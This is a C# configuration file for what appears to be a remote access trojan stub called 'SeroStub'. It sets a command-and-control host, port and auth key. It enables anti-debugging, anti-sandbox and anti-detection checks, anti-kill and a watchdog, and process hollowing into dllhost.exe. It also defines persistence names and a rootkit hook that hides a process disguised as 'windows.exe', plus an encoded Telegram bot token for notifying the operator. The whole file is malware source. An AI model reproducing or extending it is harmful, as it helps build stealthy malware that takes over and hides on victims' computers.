namespace SeroStub;

internal static class Config
{
    public static readonly string[] Hosts = new[] { "localhost" };
    public const int Port = 2727;
    public const bool UseMutex = true;
    public const string MutexName = "Global\\036e701bc96e43398326a288f2a344d7";

    public const bool AntiDebug = true;
    public const bool AntiVM = false;
    public const bool AntiDetect = true;
    public const bool AntiSandbox = true;
    public const bool BlockCis = true;

    public const bool PersistRegistry = false;
    public const bool PersistStartup = false;
    public const bool PersistTask = false;
    public const string PersistName = "windows";

    public const bool AntiKill = true;
    public const bool EnableWatchdog = true;
    public const bool EnableHollowing = true;
    public const string HollowTarget = "dllhost.exe";

    public const string AuthKey = "XbrUQWE1lZfTR4+Ho8LI73lW/1gjQiEq";
    public const string CertHash = "700A8415A26C242E4A77FC13CE862990AD2E754A988DB535291B7CCD1ACBB14C";

    // Unique per build — changes the compiled binary hash even with identical settings
    public const string BuildId = "7dfd4e2d57064a5c91a62f1b002172ac";

    public const int ReconnectDelayMs = 5000;
    public const int HeartbeatIntervalMs = 3000;

    public const string ClientIdPrefix = "";

    // HiddenProcessName = install filename without extension = DLL prefix
    // The hook DLL reads its own filename as the prefix and hides everything starting with it.
    public const string HiddenProcessName = "windows";
    public const string HiddenFileName = "windows.exe";

    public const bool EnableRootkit = false;
    public static readonly byte[] HookDllBytes   = Array.Empty<byte>();
    public static readonly byte[] HookDllBytes32 = Array.Empty<byte>();

    // Telegram notification (SFC64-encoded — never stored as plaintext in binary)
    public const bool TelegramEnabled = false;
    public static readonly byte[] TelegramTokenSfc   = new byte[] { 45, 239, 126, 98, 117, 24, 147, 140, 20, 42, 123, 63, 137, 28, 150, 159, 127, 125, 200, 188, 211, 179, 72, 205, 251, 31, 19, 14, 63, 82, 157, 205, 170, 100, 135, 126, 60, 224, 131, 31, 95, 62, 96, 156, 186, 131 };
    public static readonly byte[] TelegramChatId1Sfc = new byte[] { 36, 224, 126, 103, 119, 26, 155, 137, 23, 45 };
    public static readonly byte[] TelegramChatId2Sfc = new byte[] {  };
    public static readonly byte[] TelegramSfcSeed    = new byte[] { 18, 249, 137, 8, 101, 183, 129, 33, 234, 95, 12, 204, 155, 230, 165, 104, 124, 70, 39, 50, 248, 227, 15, 19, 25, 126, 93, 117, 194, 234, 249, 168 };
}
